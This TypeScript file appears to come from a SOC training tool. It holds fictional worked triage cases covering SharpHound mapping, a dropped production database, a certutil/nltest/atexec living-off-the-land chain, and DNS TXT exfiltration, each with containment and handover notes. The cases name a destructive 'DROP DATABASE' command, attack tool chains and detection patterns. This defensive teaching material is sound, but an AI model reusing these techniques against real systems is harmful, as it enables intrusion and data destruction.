    intel: 'Query shape (acl, session, group-membership in one burst) matches SharpHound collection. m.haas also appeared in the persistence case (EXAMPLE-PERSIST-01) — this host is already a known-compromised asset.',
    scope: 'Only eng-ws-11; but the graph collected covers the whole domain — the OUTPUT is domain-wide regardless of the single source host.',
    timeline: '07:12 SharpHound burst begins → 07:14 collection completes, output staged to %TEMP% → 07:15 SIEM signature fires → (from the persistence case) Run key already present since Nov 16.',
    malicious: 'The operator maps privilege paths for the next escalation (ties into the dc-01 priv-esc case: the graph found the delegated helpdesk path).',
    benign: 'An admin running a legitimate access-review tool — but those are ticketed and run from jump hosts, not workstations at 07:12.',
    separator: 'The source host + context: eng-ws-11 already carries an implant (persistence case); legitimate audits do not run from compromised workstations.',
    disposition: 'True Positive',
    containment: 'Treat the FULL domain as mapped: rotate credentials on the paths the graph highlights (tier-0 first), isolate eng-ws-11 (already implicated), block the staging path.',
    handover: 'TP — SharpHound domain mapping from eng-ws-11 (07:12, 2,400 LDAP queries), SAME host as the Run-key persistence case → one campaign. Domain graph exfiltrated to %TEMP%. Rotation of graph-highlighted paths started, tier-0 first. Residual: the graph tells THEM the attack path; assume the helpdesk delegation (see EXAMPLE-PRIVESC-01) is their next move — break that path today.',
  },
  // ---- L3 ---------------------------------------------------
  {
    typeId: 'impact',
    alert: {
      id: 'EXAMPLE-IMPACT-01', title: 'Production database dropped by maintenance account',
      description: 'DROP DATABASE orders on prod-db-01 executed under maintenance account at 03:12; the account’s session originated from a workstation subnet.',
      source: 'DB Audit · SIEM', severity: 'Critical', category: 'impact',
      hostname: 'prod-db-01', username: 'svc-dbmaint',
      entities: [{ value: 'prod-db-01', type: 'host' }, { value: 'svc-dbmaint', type: 'account' }],
      createdAt: '2026-11-18T03:20:00Z',
    },
    intel: 'svc-dbmaint legitimately runs maintenance — but from the JUMP HOST, never from workstation subnets. Source session: it-ws-05, the same host as the lateral-movement case (EXAMPLE-LATERAL-01).',
    scope: 'prod-db-01 is one of three databases svc-dbmaint can reach; the other two show connection attempts (blocked) seconds after the DROP. Also: backups were deleted from the staging share 20 minutes earlier — pre-impact preparation.',
    timeline: 'Nov 15–17 WMI recon identifies the maintenance path (lateral case) → Nov 18 02:52 backup staging share wiped → 03:10 svc-dbmaint session from it-ws-05 → 03:12 DROP DATABASE prod-01 → 03:12:40 attempts on db-02/db-03 (auth failure) → 03:20 DB-audit correlation fires.',
    malicious: 'The APT actor that owns it-ws-05 reached the database tier through the maintenance account and destroyed production data after removing recovery options.',
    benign: 'A failed maintenance script that ran the wrong runbook.',
    separator: 'The backup deletion BEFORE the drop + the source subnet: runbooks do not delete their own rollback path, and maintenance comes from the jump host.',
    hunt: 'Retro-sweep every session of svc-dbmaint for 30 days: two prior workstation-origin sessions found (Nov 12, Nov 16 — credential testing). All DB hosts swept for the same connection pattern: db-02 has one blocked attempt Nov 16. Dwell: credential compromise ≥12 days before impact.',
    disposition: 'True Positive',
    containment: 'Freeze it-ws-05 and all DB hosts, disable svc-dbmaint, protect remaining backups (offline copy), engage the IR bridge — this is a declared incident, not a ticket.',
    eradication: 'Rebuild prod-db-01 from the verified offline backup (the staging copy is gone), rotate svc-dbmaint + the full DB tier credentials, close the WMI path from workstations (allow-list jump host), patch the entry vector from the phishing case that started the chain. Verify: 14-day watch on DB-tier auth sources + WMI bursts — clean before declaring recovery.',
    handover: 'TP — declared incident. Destruction path: phish (Nov 15) → lateral via it-ws-05/WMI (Nov 15–17, recon of DB tier) → svc-dbmaint credential tested Nov 12/16 → backups staged away 02:52 → DROP 03:12. Recovery from offline copy; eradication per plan (rebuild + rotation + WMI lockdown). Residual: confirm no second persistence in the DB tier; the 30-day auth sweep continues; management chain notified.',
  },
  {
    typeId: 'lotl',
    alert: {
      id: 'EXAMPLE-LOTL-01', title: 'Living-off-the-land: certutil + nltest chain across 6 hosts',
      description: 'Signed binaries only: certurl cache fetch, nltest /dclist, atexec over SMB — every tool is a legit admin binary; no malware signatures fired.',
      source: 'Zeek + EDR Correlation', severity: 'High', category: 'lotl',
      username: 'a.petrov', hostname: 'it-ws-05',
      entities: [{ value: 'it-ws-05', type: 'host' }, { value: 'certutil.exe', type: 'process' }, { value: 'nltest.exe', type: 'process' }],
      createdAt: '2026-11-18T19:00:00Z',
    },
    intel: 'Every binary is signed and normal — the DETECTION is the chain: certutil downloading from a non-Microsoft host, nltest enumerating, then atexec. Behavior-only: no IOC would have caught this.',
    scope: '6 hosts show the same signed-binary chain within 40 minutes (it-ws-05 → 3 app servers → 2 file servers). No custom payload observed anywhere — pure LOLBin operation, which is why signature tooling stayed quiet.',
    timeline: '18:20 certutil cache-fetch on it-ws-05 → 18:24 nltest /dclist → 18:26–19:00 atexec + nltest across 6 hosts in dependency order (DC list → app → files) → 19:00 cross-source correlation (NDR+EDR) finally fires.',
    malicious: 'An advanced actor runs the entire operation with admin binaries — no malware to detect, moving in valid-tool camouflage.',
    benign: 'An admin doing estate maintenance with native tools (the perfect lookalike — that is the point of LOLBin).',
    separator: 'The ordering + timing: admin maintenance follows tickets and change windows; this chain ran discovery → execution in 40 minutes across tiers with no ticket, and certutil fetched from a non-Microsoft host.',
    hunt: 'Sweep 90 days of certutil-with-URL, nltest and atexec usage: the SAME chain ran twice before (Oct 29, Nov 8) — both missed because each tool is individually legitimate. Only the sequence exposes it. Dwell: ≥3 weeks.',
    disposition: 'True Positive',
    containment: 'Isolate the 6 hosts, reset a.petrov (the thread running the chain), block the certutil fetch target, snapshot the DC for forensics.',
    eradication: 'No malware to remove — remove ACCESS: rotate every credential the touched accounts could read (a.petrov was IT: assume tier-0 exposure), enforce binary allow-listing for certutil on servers, WMI/SMB restricted to jump hosts. Verify: 90-day audit of a.petrov sessions + new sequence detection rule deployed — clean repeat scan before close.',
    handover: 'TP — LOLBin campaign: signed binaries only (certutil/nltest/atexec), 6 hosts in 40 min, dwell ≥3 weeks (Oct 29 first chain — missed by signatures, caught only by sequence). Containment + eradication per plan; sequence rule now deployed as the lesson. Residual: this actor avoids malware — watch behavior, not IOCs; quarterly LOLBin sequence review scheduled.',
  },
  {
    typeId: 'multi-stage',
    alert: {
      id: 'EXAMPLE-MULTI-01', title: 'Campaign correlation: phish → persistence → C2 → discovery in one graph',
      description: 'The correlation engine links 11 alerts across 4 hosts into one campaign: the phish (Nov 15) is patient zero for the C2 + persistence + discovery sightings this week.',
      source: 'Correlation Engine · Campaign', severity: 'Critical', category: 'multi-stage',
      hostname: 'lab-ws-03', username: 'm.haas',
      entities: [{ value: 'lab-ws-03', type: 'host' }, { value: 'eng-ws-19', type: 'host' }, { value: 'eng-ws-11', type: 'host' }, { value: 'cdn-metrics.io', type: 'domain' }],
      createdAt: '2026-11-18T20:00:00Z',
    },
    intel: 'The graph ties the individual cases in this library together: EXAMPLE-PHISH-01 (entry) → EXAMPLE-PERSIST-01 (foothold) → EXAMPLE-C2-01 (channels) → EXAMPLE-DISC-01 (mapping) — the sightings were never 4 incidents.',
    scope: '4 hosts, 1 user credential (m.haas), 2 infrastructure sets (185.156.73.54 entry, cdn-metrics.io C2). Blast radius: everything m.haas + the mapped AD graph touched — by now that is an estate-level question.',
    timeline: 'Nov 15 09:14 phish click (entry) → Nov 16 07:58 persistence installed (foothold) → Nov 16+ C2 beacons (channels) → Nov 18 07:12 SharpHound mapping (prep) → 20:00 engine closes the graph into one campaign. Total: 3-day known dwell, upstream unknown.',
    malicious: 'A staged intrusion: phish for entry, Run-key persistence, Cobalt Strike for command, directory mapping for the next move — the classic chain, now visible as one graph.',
    benign: 'A series of unrelated detections that happen to share hosts and users — the correlation engine’s false-positive mode.',
    separator: 'The entity overlap itself: 4 hosts, same credential, same C2 domain, time-ordered — coincidence does not survive 4 shared entities across 11 alerts.',
    hunt: 'Retro-hunt every stage marker: phish recipients (the other 3 mailboxes), C2 domain history (3 hosts, ≥2 days), Run keys fleet-wide, SharpHound output reuse. Found: 1 more mailbox recipient with a beacon attempt that failed (AV caught it) — scope grows to 5 hosts, dwell re-anchored to Nov 15 09:02.',
    disposition: 'True Positive',
    containment: 'All 5 hosts isolated, m.haas credentials rotated, both infrastructure sets blocked/sinkholed, tier-0 rotation (the AD graph was stolen) — this is the declared-incident track, not a per-alert queue.',
    eradication: 'Remove persistence (Run keys) on all 5, capture beacon configs for full C2 map, rotate everything the AD graph exposed, close the phish entry (gateway rules + user training + the harvested credential was reset in the phish case — verify no reuse). Verify: 30-day watch on both C2 sets + Run keys + tier-0 auth sources.',
    handover: 'TP — declared incident, 11 alerts → 1 campaign: phish Nov 15 → persistence Nov 16 → C2 Nov 16+ → discovery Nov 18, 5 hosts, 1 credential, 2 infra sets. All stages eradicated per plan, 30-day verification watch running. Lessons → detection engineering: mailbox-click-to-beacon correlation now a rule; the 4 standalone cases that hid this campaign for 3 days are the teaching set for sequence-based detection.',
  },
  // v120 — the two program types. Here the alert is not an attack sighting:
  // "malicious" is the story in which the finding matters, "benign" the
  // story that closes it as a metrics or tooling artefact.
  {
    typeId: 'detection-engineering',
    alert: {
      id: 'EXAMPLE-DE-01', title: 'Rule firing at 96% FP — tuning required: the encoded-PowerShell rule is matched by the backup agent',
      description: 'Detection engineering review: 214 of the last 222 fires of the encoded-PowerShell rule closed as benign in 14 days. Every benign fire names the same parent process and the same command-line shape.',
      source: 'Detection Engineering · Metrics', severity: 'Medium', category: 'detection-engineering',
      hostname: 'bkp-svc-02', username: 'svc-backup',
      entities: [{ value: 'svc-backup', type: 'account' }, { value: 'bkp-svc-02', type: 'host' }, { value: 'proc_creation_win_suspicious_encoded_powershell', type: 'rule' }],
      createdAt: '2026-11-19T09:30:00Z',
    },
    intel: 'The rule id resolves to a live Sigma rule, last edited Nov 4 (an exclusion was added for the OLD service name). All 214 benign closes share one parent — bkpagent.exe, signed, vendor certificate valid — and decode to the same 41-line health probe. The 8 true positives in the window came from 8 different parents.',
    scope: 'Two populations trip the rule: the backup fleet (31 hosts, one service account, every fire at 02:10) and everything else. The storm began Nov 5, the morning the agent was upgraded and renamed its service account; the Nov 4 exclusion still names the previous account.',
    timeline: 'Nov 4 17:40 rule edited (exclusion for svc-backup-old) → Nov 5 02:10 agent upgrade rolls out under the new account svc-backup → Nov 5–18 214 benign fires, FP rate 96% → Nov 19 09:30 the FP-rate watch files this finding.',
    malicious: 'The rule is right and the volume is cover: an adversary reuses the backup account to run encoded PowerShell inside a 214-alert storm that nobody reads.',
    benign: 'The rule is right and the behaviour is right: the renamed backup agent trips a stale exclusion — a tuning defect, not an attack.',
    separator: 'The parent process. Every benign fire has the signed bkpagent.exe parent and an identical decoded command line; the 8 true positives had 8 unrelated parents. The rule is healthy — the EXCLUSION is stale.',
    hunt: 'Retro-hunt the 8 true positives the storm buried: 6 were ticketed IT deployment scripts; 2 are open, both on hosts outside the backup fleet, both with a browser parent. Those 2 become incident cases — the finding is where they surfaced.',
    disposition: 'True Positive',
    containment: 'Tune, never silence: add an exclusion keyed on the SIGNED PARENT (bkpagent.exe + command-line hash), not on the account — accounts are reusable. Ship it behind a canary test and keep the rule live for every other parent.',
    eradication: 'Fix the process, not only the rule: exclusion keyed on signed parent; a canary test in the rule pipeline (the benign probe must stop firing, the 2 open shapes must keep firing); a rename-review step in the agent-upgrade runbook; the FP-rate watch stays at 80%. Verify by re-reading 14 days of fires by hand: FP rate 96% → 4%, no true positive lost.',
    handover: 'DE finding closed — encoded-PowerShell rule at 96% FP from a renamed backup service account; exclusion re-keyed on the signed parent, canary test added to the rule pipeline. 2 true positives pulled out of the storm and opened as incidents (browser-parent encoded PowerShell on 2 non-backup hosts) — the storm was hiding them. Lesson: exclusions keyed on account names break at every rename; key them on the signed parent instead.',
  },
  {
    typeId: 'hunt-finding',
    alert: {
      id: 'EXAMPLE-HUNT-01', title: 'Hunt program: hypothesis confirmed — staged archives leaving through DNS TXT on a build server',
      description: 'Hypothesis H-114 ("staged data leaves through DNS TXT queries with long labels") was tested against 90 days of resolver logs. One host matches the shape: 412 queries in 11 nights, each label decoding to a chunk of a different archive hash.',
      source: 'Threat Hunting · Program', severity: 'High', category: 'hunt-finding',
      hostname: 'build-ws-07', username: 'ci-agent',
      entities: [{ value: 'build-ws-07', type: 'host' }, { value: 'ci-agent', type: 'account' }, { value: 'cdn-metrics.io', type: 'domain' }],
      createdAt: '2026-11-20T15:10:00Z',
    },
    intel: 'Resolver logs: 412 TXT queries for *.cdn-metrics.io from build-ws-07 only, 01:00–03:00 UTC, jitter ±20 minutes. Labels are 58 characters of base64url; decoded, each carries 32 bytes of a SHA-256 — a different digest every night. No other host on the estate queries that zone.',
    scope: 'One host of 411 searched. build-ws-07 is a CI runner running the ci-agent service account (pull access to 3 source repositories). Datasets searched and EMPTY: proxy logs and egress volumes (412 TXT answers total 61 KB — invisible to volume rules). Endpoint process logs are NOT retained for CI runners past 7 days.',
    timeline: 'Sep 1 hunt window opens → Oct 30 first labelled TXT query (dwell anchor) → nightly 01:00–03:00 since → Nov 12 the C2 case (EXAMPLE-C2-01) sinkholes cdn-metrics.io for beacon traffic, but only its A/AAAA records — the TXT channel kept working → Nov 20 the hunt closes the graph.',
    malicious: 'An implant on the build server is exfiltrating source in 32-byte chunks over DNS TXT — slow, small, and invisible to every volume rule.',
    benign: 'A CI tool’s telemetry uses DNS TXT for configuration — a legitimate resolver probe with structured labels.',
    separator: 'The label content. A config probe repeats ONE fixed label; these labels decode to a different archive digest every night. That is data, not a heartbeat.',
    hunt: 'Extended to the other 16 CI runners and the 3 repositories ci-agent can read: no second host queries the zone, but the repository audit log shows one 2.1 GB clone by ci-agent at 00:40 on Oct 30 — nine hours before the first labelled query. The hunt began as a hypothesis and ends as an incident.',
    disposition: 'True Positive',
    containment: 'Isolate build-ws-07, rotate ci-agent, sinkhole the WHOLE cdn-metrics.io zone (TXT included — the earlier sinkhole covered A/AAAA only), and treat the 3 repositories as exposed.',
    eradication: 'Rebuild the runner from image (process logs were not retained, so the implant cannot be attributed — that is a finding too), establish what the 3 repositories contained, rotate every secret the runner could read. Verify with 30 days of resolver logs for the label shape across the estate, plus a new analytics rule: high-entropy TXT labels, any zone.',
    handover: 'Hunt H-114 confirmed → incident: build-ws-07 exfiltrated source in 32-byte DNS TXT chunks nightly from Oct 30 (dwell ≥3 weeks). 1 host, 1 service account, 3 repositories exposed. Gaps recorded for detection engineering: no rule covered high-entropy TXT labels, and CI process logs expire after 7 days — that telemetry gap is why attribution is impossible. Rule request filed; CI log retention raised to 30 days.',
  },
]

export const WORKED_EXAMPLE_COUNT = WORKED_EXAMPLES.length

export function exampleFor(typeId: string): WorkedExample | undefined {
  return WORKED_EXAMPLES.find((e) => e.typeId === typeId)
}

/** the example alerts as pool rows (engine-shaped, EXAMPLE- ids) */
export function exampleAlerts(): Array<typeof WORKED_EXAMPLES[number]['alert']> {
  return WORKED_EXAMPLES.map((e) => e.alert)
}

/** the worked answer for every step of a level’s track, interpolated
 *  from the example’s findings — the study-mode teaching content */
export function workedNotesFor(example: WorkedExample, level: TrackLevel): Record<string, string> {
  const a = example.alert
  const ents = (a.entities ?? []).map((e) => (e.type ? `${e.type}: ` : '') + e.value).join(' · ') || 'no entities named'
  const notes: Record<string, string> = {
    read: `Claim: “${a.title}” — ${a.description} Entities: ${ents}. Source ${a.source} at ${a.createdAt.slice(11, 16)} UTC, severity ${a.severity}.`,
    enrich: example.intel,
    correlate: example.scope,
    timeline: example.timeline,
    hypotheses: `Malicious story: ${example.malicious} Benign twin: ${example.benign} Separator: ${example.separator}`,
    hunt: example.hunt ?? `Retro-hunt: sweep history for the same pattern — first prior sighting re-anchors the dwell time. For this example: ${example.scope}`,
    decide: `Disposition: ${example.disposition}. ${example.containment}`,
    eradicate: example.eradication ?? `Eradication: remove the foothold (persistence, credentials, entry vector), then verify — re-scan and watch. For this example: ${example.containment}`,
    document: example.handover,
  }
  // keep only the steps this level’s track actually walks
  const trackIds = new Set(trackStepsFor(level).map((s) => s.id))
  return Object.fromEntries(Object.entries(notes).filter(([id]) => trackIds.has(id)))
}
